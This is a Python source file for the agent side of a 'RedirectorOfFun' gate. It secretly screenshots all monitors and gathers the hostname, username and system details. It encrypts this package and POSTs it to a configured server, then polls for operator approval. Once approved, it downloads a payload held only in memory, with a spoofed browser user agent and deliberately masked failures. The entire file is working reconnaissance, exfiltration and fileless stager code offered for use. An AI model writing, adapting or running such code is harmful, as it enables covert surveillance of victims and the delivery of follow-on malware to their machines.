#!/usr/bin/env python3
"""
rof_agent.py - RedirectorOfFun "submission gate" agent.

Implements the agent side of an RoF verification gate:
  1. collects sysinfo + screenshot (PNG generated in memory, stdlib only)
  2. encrypts the package per the link's cipher template
     (none / base64 / xor / aes256 -- mirror of gates/crypto_utils.decrypt_blob)
  3. POSTs the blob to the link path  -> queues a Submission, returns held view
  4. polls GET on the same path       -> held view while approval is pending
  5. once approved, GET returns the interstitial page with a signed ?dl= token
     (valid 180 s)
  6. GET on the ?dl= URL              -> payload bytes, kept in memory only

Nothing is written to disk anywhere in this flow.
Tested against the RedirectorOfFun source (crypto round-trip + mock server).

Edit the CONFIG block so it matches the link's RoF configuration.
"""

import base64
import getpass
import hashlib
import json
import platform
import re
import struct
import sys
import time
import zlib
from urllib.error import HTTPError, URLError
from urllib.parse import urljoin
from urllib.request import Request, urlopen

# ============================ CONFIG ======================================
# Every value here must match the RoF link (panel -> link detail) exactly.
LINK_URL = "http://10.1.1.10/gz8ga/kakaha1"

CIPHER = "base64"   # link.cipher:  none | base64 | xor | aes256
CIPHER_KEY = ""     # link.cipher_key  (xor: passphrase; aes256: 64-hex or passphrase)
CIPHER_IV = ""      # link.cipher_iv   (aes256 only: 32 hex chars = 16 bytes)

# link.expected_fields -- every listed field must exist in the package JSON,
# or the server records a "missing expected fields" hit and drops it.
EXPECTED_FIELDS = ["hostname", "user", "sysinfo", "screenshot"]

POLL_INTERVAL = 3.0   # seconds between approval polls
POLL_TIMEOUT = 300.0  # max seconds to wait for operator/auto-rule approval
# ==========================================================================


# --------------------------------------------------------------------------
# Screenshot capture: real screen when possible, in memory only.
#   Windows : 1) ctypes + GDI (pure stdlib, full virtual screen)
#             2) PowerShell + System.Drawing fallback
#   other   : mss / Pillow if installed (optional third-party)
#   fallback: generated gradient PNG (headless boxes)
# RoF classifies the field purely by PNG magic bytes, but a 1x1 pixel is
# nearly invisible on the panel dashboard -- hence a real capture.
# --------------------------------------------------------------------------
def _png_chunk(tag: bytes, data: bytes) -> bytes:
    body = tag + data
    return struct.pack(">I", len(data)) + body + struct.pack(">I", zlib.crc32(body) & 0xFFFFFFFF)


def _encode_png(width: int, height: int, color_type: int, rows) -> bytes:
    """rows: iterable of raw scanline bytes (no filter byte). color_type 2=RGB, 6=RGBA."""
    ihdr = struct.pack(">IIBBBBB", width, height, 8, color_type, 0, 0, 0)
    raw = b"".join(b"\x00" + row for row in rows)  # filter 0 per scanline
    return (b"\x89PNG\r\n\x1a\n"
            + _png_chunk(b"IHDR", ihdr)
            + _png_chunk(b"IDAT", zlib.compress(raw, 6))
            + _png_chunk(b"IEND", b""))


def _png_size(png: bytes):
    return struct.unpack(">II", png[16:24])


def build_png(width: int = 320, height: int = 200) -> bytes:
    """Placeholder gradient (headless / capture failed)."""
    rows = []
    for y in range(height):
        r = y * 255 // max(height - 1, 1)
        rows.append(bytes((r, 90, 255 - r)) * width)
    return _encode_png(width, height, 2, rows)


def _bgra_to_rgba_rows(raw: bytes, width: int, height: int, opaque: bool = True):
    """DIB/mss give BGRA bottom-up or top-up raw bytes; PNG wants RGBA.
    Forced opaque alpha: screen captures carry meaningless alpha, and PNG
    viewers would composite an alpha=0 screenshot to invisibility."""
    stride = width * 4
    rows = []
    for y in range(height):
        row = raw[y * stride:(y + 1) * stride]
        out = bytearray(stride)
        out[0::4] = row[2::4]   # R <- B
        out[1::4] = row[1::4]   # G <- G
        out[2::4] = row[0::4]   # B <- R
        out[3::4] = b"\xff" * width if opaque else row[3::4]
        rows.append(bytes(out))
    return rows


_B64_LIMIT = 3_000_000   # gate rejects submission bodies > 4MB; stay clear


def _halve_rgba(rows, width: int, height: int):
    """Box-filter 2x2 downscale of RGBA scanlines."""
    nw, nh = width // 2, height // 2
    out = []
    for y in range(nh):
        top, bot = rows[2 * y], rows[2 * y + 1]
        line = bytearray(nw * 4)
        for x in range(nw):
            i = x * 8
            for c in range(4):
                line[x * 4 + c] = (top[i + c] + top[i + 4 + c] +
                                   bot[i + c] + bot[i + 4 + c]) // 4
        out.append(bytes(line))
    return out, nw, nh


def _fit_size(width: int, height: int, rows, color_type: int = 6) -> bytes:
    """Re-encode, halving until the base64 fits the submission size cap."""
    while True:
        png = _encode_png(width, height, color_type, rows)
        if len(base64.b64encode(png)) <= _B64_LIMIT or width < 64 or height < 64:
            return png
        rows, width, height = _halve_rgba(rows, width, height)


def _capture_windows_gdi() -> bytes:
    """Full virtual screen (all monitors) via ctypes+GDI. Stdlib only."""
    import ctypes
    from ctypes import wintypes

    user32 = ctypes.windll.user32
    gdi32 = ctypes.windll.gdi32

    user32.GetDC.restype = ctypes.c_void_p
    user32.GetDC.argtypes = [ctypes.c_void_p]
    user32.ReleaseDC.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    gdi32.CreateCompatibleDC.restype = ctypes.c_void_p
    gdi32.CreateCompatibleDC.argtypes = [ctypes.c_void_p]
    gdi32.CreateCompatibleBitmap.restype = ctypes.c_void_p
    gdi32.CreateCompatibleBitmap.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_int]
    gdi32.SelectObject.restype = ctypes.c_void_p
    gdi32.SelectObject.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    gdi32.BitBlt.restype = wintypes.BOOL
    gdi32.BitBlt.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int,
                             ctypes.c_int, ctypes.c_void_p, ctypes.c_int, ctypes.c_int,
                             wintypes.DWORD]
    gdi32.GetDIBits.restype = ctypes.c_int
    gdi32.GetDIBits.argtypes = [ctypes.c_void_p, ctypes.c_void_p, wintypes.UINT,
                                wintypes.UINT, ctypes.c_void_p, ctypes.c_void_p, wintypes.UINT]
    gdi32.DeleteObject.argtypes = [ctypes.c_void_p]
    gdi32.DeleteDC.argtypes = [ctypes.c_void_p]

    # SM_*VIRTUALSCREEN = full bounding box of all monitors (origin may be < 0)
    x = user32.GetSystemMetrics(76)   # SM_XVIRTUALSCREEN
    y = user32.GetSystemMetrics(77)   # SM_YVIRTUALSCREEN
    w = user32.GetSystemMetrics(78)   # SM_CXVIRTUALSCREEN
    h = user32.GetSystemMetrics(79)   # SM_CYVIRTUALSCREEN
    if w <= 0 or h <= 0:              # paranoia: fall back to primary
        x = y = 0
        w = user32.GetSystemMetrics(0)
        h = user32.GetSystemMetrics(1)
    if w <= 0 or h <= 0:
        raise RuntimeError("no screen metrics")

    SRCCOPY, DIB_RGB_COLORS, BI_RGB = 0x00CC0020, 0, 0

    class BITMAPINFOHEADER(ctypes.Structure):
        _fields_ = [("biSize", wintypes.DWORD), ("biWidth", ctypes.c_long),
                    ("biHeight", ctypes.c_long), ("biPlanes", wintypes.WORD),
                    ("biBitCount", wintypes.WORD), ("biCompression", wintypes.DWORD),
                    ("biSizeImage", wintypes.DWORD), ("biXPelsPerMeter", ctypes.c_long),
                    ("biYPelsPerMeter", ctypes.c_long), ("biClrUsed", wintypes.DWORD),
                    ("biClrImportant", wintypes.DWORD)]

    class BITMAPINFO(ctypes.Structure):
        _fields_ = [("bmiHeader", BITMAPINFOHEADER), ("bmiColors", wintypes.DWORD * 3)]

    screen_dc = mem_dc = bmp = None
    try:
        screen_dc = user32.GetDC(None)
        mem_dc = gdi32.CreateCompatibleDC(screen_dc)
        bmp = gdi32.CreateCompatibleBitmap(screen_dc, w, h)
        gdi32.SelectObject(mem_dc, bmp)
        if not gdi32.BitBlt(mem_dc, 0, 0, w, h, screen_dc, x, y, SRCCOPY):
            raise RuntimeError("BitBlt failed")

        bmi = BITMAPINFO()
        bmi.bmiHeader.biSize = ctypes.sizeof(BITMAPINFOHEADER)
        bmi.bmiHeader.biWidth = w
        bmi.bmiHeader.biHeight = -h          # negative = top-down rows
        bmi.bmiHeader.biPlanes = 1
        bmi.bmiHeader.biBitCount = 32
        bmi.bmiHeader.biCompression = BI_RGB

        buf = (ctypes.c_ubyte * (w * h * 4))()
        if gdi32.GetDIBits(mem_dc, bmp, 0, h, buf, ctypes.byref(bmi), DIB_RGB_COLORS) != h:
            raise RuntimeError("GetDIBits failed")
    finally:
        if bmp: gdi32.DeleteObject(bmp)
        if mem_dc: gdi32.DeleteDC(mem_dc)
        if screen_dc: user32.ReleaseDC(None, screen_dc)

    return _fit_size(w, h, _bgra_to_rgba_rows(bytes(buf), w, h, opaque=True))


def _capture_windows_powershell() -> bytes:
    """Fallback: PowerShell + System.Drawing, MemoryStream -> base64 stdout."""
    import subprocess
    ps = (
        "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; "
        "$vs = [System.Windows.Forms.SystemInformation]::VirtualScreen; "
        "$bmp = New-Object System.Drawing.Bitmap $vs.Width, $vs.Height; "
        "$g = [System.Drawing.Graphics]::FromImage($bmp); "
        "$g.CopyFromScreen($vs.Left, $vs.Top, 0, 0, $bmp.Size); "
        "$ms = New-Object System.IO.MemoryStream; "
        "$bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png); "
        "$g.Dispose(); $bmp.Dispose(); "
        "Write-Output ([Convert]::ToBase64String($ms.ToArray()))"
    )
    last_err = None
    for exe in ("powershell", "pwsh"):
        try:
            out = subprocess.run([exe, "-NoProfile", "-NonInteractive", "-Command", ps],
                                 capture_output=True, timeout=60)
        except FileNotFoundError:
            continue
        if out.returncode != 0:
            last_err = out.stderr.decode("utf-8", "replace")[:300]
            continue
        line = out.stdout.decode("utf-8", "replace").strip().splitlines()
        if line:
            return base64.b64decode(line[-1])
    raise RuntimeError(f"powershell capture failed: {last_err or 'powershell not found'}")


def _capture_mss() -> bytes:
    import mss
    with mss.mss() as sct:
        shot = sct.grab(sct.monitors[0])   # monitors[0] = full virtual screen
        return _fit_size(shot.width, shot.height,
                         _bgra_to_rgba_rows(shot.raw, shot.width, shot.height))


def _capture_pillow() -> bytes:
    from PIL import ImageGrab
    img = ImageGrab.grab(all_screens=True).convert("RGBA")
    w, h = img.size
    raw = img.tobytes()
    return _fit_size(w, h, [raw[y * w * 4:(y + 1) * w * 4] for y in range(h)])


def capture_screenshot():
    """Returns (png_bytes, source_name). Never raises; placeholder as last resort."""
    if sys.platform == "win32":
        for name, fn in (("gdi", _capture_windows_gdi),
                         ("powershell", _capture_windows_powershell)):
            try:
                return fn(), name
            except Exception:
                continue
    else:
        for name, fn in (("mss", _capture_mss), ("pillow", _capture_pillow)):
            try:
                return fn(), name
            except Exception:
                continue
    return build_png(), "placeholder"


# --------------------------------------------------------------------------
# Package assembly (field names must cover expected_fields)
# --------------------------------------------------------------------------
def collect_package(screenshot_png: bytes) -> dict:
    return {
        "hostname": platform.node(),
        "user": getpass.getuser(),
        "sysinfo": (f"{platform.system()} {platform.release()} "
                    f"({platform.version()}); cpu={platform.processor() or 'unknown'}"),
        "screenshot": base64.b64encode(screenshot_png).decode(),
    }


# --------------------------------------------------------------------------
# Encryption -- exact reverse of gates/crypto_utils.decrypt_blob():
#   none   -> the raw JSON itself
#   base64 -> b64(JSON)
#   xor    -> b64(XOR(JSON, key))          key bytes, cyclic
#   aes256 -> b64(AES-256-CBC(JSON, key, iv))  PKCS7; key = 32-byte hex else
#             SHA-256(passphrase); iv = 16 bytes from hex
# --------------------------------------------------------------------------
def encrypt_blob(plaintext: bytes) -> bytes:
    if CIPHER == "none":
        return plaintext

    if CIPHER == "base64":
        return base64.b64encode(plaintext)

    if CIPHER == "xor":
        if not CIPHER_KEY:
            raise ValueError("CIPHER=xor requires CIPHER_KEY")
        key = CIPHER_KEY.encode()
        return base64.b64encode(bytes(b ^ key[i % len(key)] for i, b in enumerate(plaintext)))

    if CIPHER == "aes256":
        if not CIPHER_KEY or not CIPHER_IV:
            raise ValueError("CIPHER=aes256 requires CIPHER_KEY and CIPHER_IV")
        try:
            key = bytes.fromhex(CIPHER_KEY.strip())
            if len(key) != 32:
                key = hashlib.sha256(CIPHER_KEY.encode()).digest()
        except ValueError:
            key = hashlib.sha256(CIPHER_KEY.encode()).digest()
        iv = bytes.fromhex(CIPHER_IV.strip())
        if len(iv) != 16:
            raise ValueError("CIPHER_IV must be 16 bytes (32 hex chars)")
        from cryptography.hazmat.primitives import padding
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        padder = padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        encryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return base64.b64encode(encryptor.update(padded) + encryptor.finalize())

    raise ValueError(f"unknown CIPHER {CIPHER!r} (expected none|base64|xor|aes256)")


# --------------------------------------------------------------------------
# Minimal HTTP helpers (stdlib urllib only, no requests)
# --------------------------------------------------------------------------
def http_request(url: str, data: bytes = None, timeout: float = 20):
    req = Request(url, data=data, method="POST" if data is not None else "GET",
                  headers={"Content-Type": "application/octet-stream",
                           "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})
    try:
        with urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.headers, resp.read()
    except HTTPError as exc:            # 4xx/5xx still carry a body
        return exc.code, exc.headers, exc.read()
    except URLError as exc:
        sys.exit(f"[-] connection failed: {exc.reason}")


# The interstitial page (templates/gates/download.html) exposes the signed
# continuation link in two anchors; the test suite matches the same pattern.
DL_RE = re.compile(rb'href="([^"]*\?dl=[^"]+)"')


# --------------------------------------------------------------------------
# Main flow
# --------------------------------------------------------------------------
def main() -> int:
    screenshot_png, shot_src = capture_screenshot()
    sw, sh = _png_size(screenshot_png)
    print(f"[+] screenshot: {sw}x{sh} via {shot_src} ({len(screenshot_png)} bytes)")

    package = collect_package(screenshot_png)
    missing = [f for f in EXPECTED_FIELDS if f not in package]
    if missing:
        print(f"[-] package does not cover expected fields {EXPECTED_FIELDS}")
        return 1

    blob = encrypt_blob(json.dumps(package).encode())
    print(f"[+] package: {len(package)} fields, blob {len(blob)} bytes (cipher={CIPHER})")

    # 1) submit the package
    status, _, body = http_request(LINK_URL, data=bytes(blob))
    print(f"[+] POST {LINK_URL} -> {status} ({len(body)}B); queued for approval")
    if status == 404:
        print("[-] 404: link unknown, wrong path, or your IP is banned")
        return 1
    if status == 410:
        print("[-] 410: link expired/out of uses")
        return 1
    # NOTE: RoF masks failures on purpose -- a rejected (undecryptable or
    # field-missing) package returns the SAME held view as a valid one, so a
    # bad submission only shows up as a poll that never gets approved.

    # 2) poll until approved; the interstitial signals approval
    deadline = time.time() + POLL_TIMEOUT
    polls = 0
    while time.time() < deadline:
        time.sleep(POLL_INTERVAL)
        polls += 1
        status, _, body = http_request(LINK_URL)
        if status == 404:
            print("[-] 404 while polling: submission denied (on_deny=not_found) "
                  "or path lost")
            return 1
        if status == 410:
            print("[-] 410: link expired/out of uses")
            return 1
        match = DL_RE.search(body)
        if status == 200 and match:
            dl_url = urljoin(LINK_URL, match.group(1).decode())
            print(f"[+] approved after {polls} poll(s); interstitial served")
            # 3) fetch the bytes -- token is only good for 180 s
            fstatus, fheaders, payload = http_request(dl_url, timeout=60)
            if fstatus != 200:
                print(f"[-] dl fetch -> {fstatus}")
                return 1
            disposition = fheaders.get("Content-Disposition", "")
            print(f"[+] downloaded {len(payload)} bytes  {disposition}")
            handle_payload(payload)
            return 0
        print(f"    poll #{polls} -> {status} ({len(body)}B), still pending")
    print("[-] timed out waiting for approval")
    return 1


def handle_payload(payload: bytes) -> None:
    """Do your in-memory work here. `payload` never touches the disk."""
    print(f"[i] sha256: {hashlib.sha256(payload).hexdigest()}")
    print(f"[i] first 64 bytes: {payload[:64]!r}")


if __name__ == "__main__":
    sys.exit(main())
